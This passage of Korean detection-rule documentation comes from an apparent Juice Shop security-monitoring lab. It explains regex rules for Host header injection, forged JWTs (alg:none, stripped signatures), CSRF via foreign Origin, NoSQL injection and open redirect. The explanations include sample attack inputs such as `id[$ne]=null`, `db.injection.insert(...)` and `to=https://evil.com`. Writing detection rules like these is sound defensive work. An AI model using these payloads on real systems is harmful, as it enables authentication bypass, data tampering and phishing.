  | 2 | `NOT REGEX '(?im)^host:\s*(juice-shop\|localhost\|127\.0\.0\.1\|[a-z0-9-]+\.ap-northeast-2\.elb\.amazonaws\.com)(:\d+)?$'` | `host:` 값이 허용 호스트(로컬·`juice-shop`·서울 리전 ALB 도메인, 선택적 `:포트`)와 **일치하지 않음** | 비밀번호 재설정 링크의 도메인을 공격자 서버로 바꿔 토큰을 가로채거나(Password Reset Poisoning), 캐시 서버에 악성 응답을 저장(Web Cache Poisoning), 내부 가상 호스트로 라우팅을 우회하는 **Host Header Injection 공격** | `host: evil.example` → **탐지** / `host: my-alb-123.ap-northeast-2.elb.amazonaws.com` → 통과 |
- **4. 왜 이렇게 탐지하는가**:
  - 1번(`REGEX`)과 2번(`NOT REGEX`)을 `AND`로 묶어 `host:` 헤더가 아예 없는 로그의 오탐을 막는다.
  - `G-12` · `G-10`에서 ALB가 매일 재생성되어 도메인 숫자가 바뀌므로 시드 기본값은 `*.ap-northeast-2.elb.amazonaws.com` 패턴을 사용한다.
  - **운영 주의:** 서울 리전의 타 ALB 주소도 통과하거나 별도 커스텀 도메인 사용 시 정상 요청이 오탐될 수 있으므로, 실제 고정 ALB DNS 또는 커스텀 도메인이 확정되면 `detect.detect_rules`의 `R-020`(및 `R-022` Origin) 허용 호스트 정규식을 해당 도메인으로 좁혀 갱신해야 한다.

---

### R-021 · 비정상 JWT 탐지 (`P2`)
- **파일**: `data/postgres-init/rules/g17a/R-021_abnormal_jwt.sql`
- **1. 탐지해야 하는 공격**: JWT의 서명 알고리즘을 `none`으로 변조하거나 서명을 지워 인증을 우회하려는 공격.
- **2. 연산자 표기**:
  ```text
  http_headers REGEX '(?m)^(?i:authorization:\s*bearer\s+)(eyJ[A-Za-z0-9_-]*\.eyJ[A-Za-z0-9_-]*\.\s*$|eyJhbGciOiJub25l|[^.\s]+$)'
  ```
- **3. 정규식 조각별 해석** (`(?m)` 줄 단위, `(?i:...)`는 `authorization: bearer` 부분만 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `^(?i:authorization:\s*bearer\s+)` | 줄 시작이 `authorization: bearer ` (대소문자 무시) | *(대상 지정)* Bearer 인증 토큰을 전달하는 요청 헤더만 정밀 검사 | `authorization: Bearer ...` |
  | 2 | `eyJ[A-Za-z0-9_-]*\.eyJ[A-Za-z0-9_-]*\.\s*$` | `헤더.페이로드.` 형태로 **3번째 서명 부분이 비어 있음** | 페이로드의 권한(`role: admin` 등)을 임의로 바꾼 뒤 서명부를 지워 검증 로직 허점을 노리는 **JWT 서명 제거(Signature Stripping) 인증 우회** | `eyJ... .eyJ... .` (서명 없음) |
  | 3 | `eyJhbGciOiJub25l` | `{"alg":"none`의 Base64URL 인코딩 문자열 | JWT 헤더의 서명 알고리즘을 `none`으로 변조해 서버가 서명 검증 자체를 건너뛰게 만드는 **JWT `alg:none` 인증 우회 공격** | `Bearer eyJhbGciOiJub25lIi...` |
  | 4 | `[^.\s]+$` | 점(`.`)이 하나도 없는 깨진 Bearer 토큰 | JWT 파서 예외 유발·비정상 토큰 퍼징(Fuzzing)·오류 메시지 정보 노출을 노리는 **비정상 토큰 퍼징 · 인증 우회 시도** | `Bearer invalidtoken123` |
- **4. 왜 이렇게 탐지하는가**:
  - 정상 3단 JWT(`header.payload.signature`)는 통과시키고, 실제 JWT 위변조에 쓰이는 3가지 비정상 형태만 정확히 걸러내기 위해 Base64 대소문자를 보존한 `REGEX`를 사용한다.

---

### R-022 · 비정상 Origin 접근 (`P3`)
- **파일**: `data/postgres-init/rules/g17a/R-022_abnormal_origin.sql`
- **1. 탐지해야 하는 공격**: 외부 사이트에서 상태 변경 요청을 보내는 CSRF 및 비인가 크로스 오리진 요청.
- **2. 연산자 표기**:
  ```text
  (http_method  IN        ('POST', 'PUT', 'DELETE', 'PATCH'))
  AND (http_headers REGEX     '(?im)^origin:\s*\S')
  AND (http_headers NOT REGEX '(?im)^origin:\s*https?://(juice-shop|localhost|127\.0\.0\.1|[a-z0-9-]+\.ap-northeast-2\.elb\.amazonaws\.com)(:\d+)?$')
  ```
- **3. 조건 조각별 해석**:
  | # | 조건 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 / 통과 예시 |
  |---|---|---|---|---|
  | 1 | `http_method IN ('POST','PUT','DELETE','PATCH')` | 서버 상태를 바꾸는 요청 메서드일 때만 검사 | *(대상 한정)* 데이터 변경·계정 조작·삭제 등 피해가 발생하는 상태 변경 요청에만 집중 | `POST` → 검사 / `GET` → 통과 |
  | 2 | `REGEX '(?im)^origin:\s*\S'` | `origin:` 헤더가 실제로 존재할 때만 검사 | *(사전 조건)* 브라우저 외부(CLI·서버 간 호출)의 `Origin` 미포함 정상 요청 오탐 방지 | `origin: https://evil.com` → 존재 / `origin` 없음 → 통과 |
  | 3 | `NOT REGEX '(?im)^origin:\s*https?://(허용호스트)(:\d+)?$'` | `origin:` 값이 `http://`·`https://` + 허용 도메인(ALB·로컬)과 **일치하지 않음** | 피해자가 로그인된 상태에서 공격자 외부 웹페이지가 몰래 상태 변경 요청을 보내게 만드는 **CSRF(Cross-Site Request Forgery) · 비인가 Cross-Origin API 악용** | `origin: https://evil-csrf.example` → **탐지** |
- **4. 왜 이렇게 탐지하는가**:
  - 3개 조건을 `AND`로 묶어 ① 단순 조회(`GET`) ② `Origin` 헤더가 없는 CLI/서버 간 호출 ③ 정상 ALB 출처 요청의 오탐을 모두 걸러낸다.

---

### R-023 · NoSQL Injection (`P2`)
- **파일**: `data/postgres-init/rules/g17a/R-023_nosqli.sql`
- **1. 탐지해야 하는 공격**: MongoDB 연산자(`$ne`, `$where` 등)나 DB 쿼리 함수를 주입해 인증을 우회하거나 데이터를 조회·삭제하는 공격.
- **2. 연산자 표기**:
  ```text
  (url_path  REGEX NoSQL패턴)
  OR (url_query REGEX NoSQL패턴)
  ```
- **3. `NoSQL패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 예시 |
  |---|---|---|---|---|
  | 1 | `\$(ne\|gt\|gte\|lt\|lte\|regex\|where\|exists)\b` | `$` 뒤에 MongoDB 비교·실행 연산자(단어 경계 `\b`) | `password[$ne]=null`·`[$gt]=`로 비밀번호를 몰라도 로그인하는 **NoSQL 인증 우회**, `[$regex]`로 비밀번호를 한 글자씩 추론하는 **Blind NoSQL 추출**, `[$where]`로 서버 측 JavaScript를 실행하는 **SSJI(Server-Side JS Injection)** | `id[$ne]=null`, `pass[$gt]=` |
  | 2 | `%24(ne\|gt\|gte\|lt\|lte\|regex\|where\|exists)\b` | `$`가 `%24`로 URL 인코딩된 MongoDB 연산자 | `$` 문자를 `%24`로 인코딩해 평문 필터링을 피하려는 **인코딩 우회 NoSQL Injection** | `id[%24ne]=null` |
  | 3 | `db\.[a-z0-9_]+\.(find\|insert\|drop\|remove)\(` | `db.<컬렉션명>.<메서드>(` MongoDB 쉘 쿼리 호출 | 서버 측 JS 평가 지점에 MongoDB 쿼리를 직접 주입해 데이터를 조회(`find`), 위변조(`insert`), 전체 삭제(`drop`·`remove`)하는 **NoSQL 쉘 명령 주입 · 데이터 파괴 공격** | `db.injection.insert({success:1})` |
- **4. 왜 이렇게 탐지하는가**:
  - `$` 하나만 보면 금액(`$10`)에 오탐이 나므로 `$`+MongoDB 연산자 키워드(`\b`) 조합과 `db.<컬렉션>.<메서드>(` 구문만 `REGEX`로 잡는다.

---

### R-024 · 비허용 외부 리다이렉트 (`P2`)
- **파일**: `data/postgres-init/rules/g17a/R-024_open_redirect.sql`
- **1. 탐지해야 하는 공격**: 정상 사이트의 이동 파라미터에 외부 피싱 사이트 주소를 끼워 넣어 사용자를 유도하는 Open Redirect 공격.
- **2. 연산자 표기**:
  ```text
  (url_path  REGEX 리다이렉트패턴)
  OR (url_query REGEX 리다이렉트패턴)
  ```
- **3. `리다이렉트패턴` 조각별 해석** (`(?i)` 대소문자 무시):
  | # | 정규식 조각 | 한국어 해석 | 막는 공격 (공격 행위) | 잡히는 / 통과 예시 |
  |---|---|---|---|---|
  | 1 | `(redirect\|next\|return\|returnurl\|to\|dest\|target)=` | 이동 주소를 받는 대표적인 리다이렉트 파라미터 이름 + `=` | *(대상 지정)* 로그인·결제 후 돌아갈 URL을 지정하는 대표 이동 파라미터를 식별 | `to=...`, `redirect=...`, `next=...` |
  | 2 | `(https?(:\|%3a)(//\|%2f%2f) \| // \| %2f%2f)` | 바로 뒤에 외부 프로토콜(`http://`, `https://`) 또는 프로토콜 생략 외부 이동(`//`, `%2f%2f`)이 옴 | 정상 서비스 도메인의 신뢰도를 악용해 피해자를 공격자의 피싱 사이트나 악성코드 유포 페이지로 자동 이동시키거나 OAuth 인증 코드를 외부로 유출시키는 **Open Redirect(피싱 유도 · 토큰 탈취, 프로토콜 생략 `//` 우회 포함)** | `to=https://evil.com` → **탐지** / `to=/home` → 통과 |
- **4. 왜 이렇게 탐지하는가**:
  - 내부 상대 경로(`/home`, `/login`)는 정상 기능이므로 통과시키고, 리다이렉트 파라미터 값이 외부 도메인 이동(`http(s)://`, `//`)을 가리킬 때만 `REGEX`로 탐지한다.
  - `[2026-12-29 보완]` 파라미터 이름 앞 경계(`(?:^|[?&/;])`)를 추가해 `photo=https://`처럼 끝 글자가 `to=`와 우연히 겹치는 오탐을 막고, G-06a 1단계 중첩(`all` + `any` + `not_regex`)으로 Juice Shop의 공식 GitHub 링크(`/redirect?to=https://github.com/juice-shop/juice-shop`) 단독 요청을 예외 처리한다.
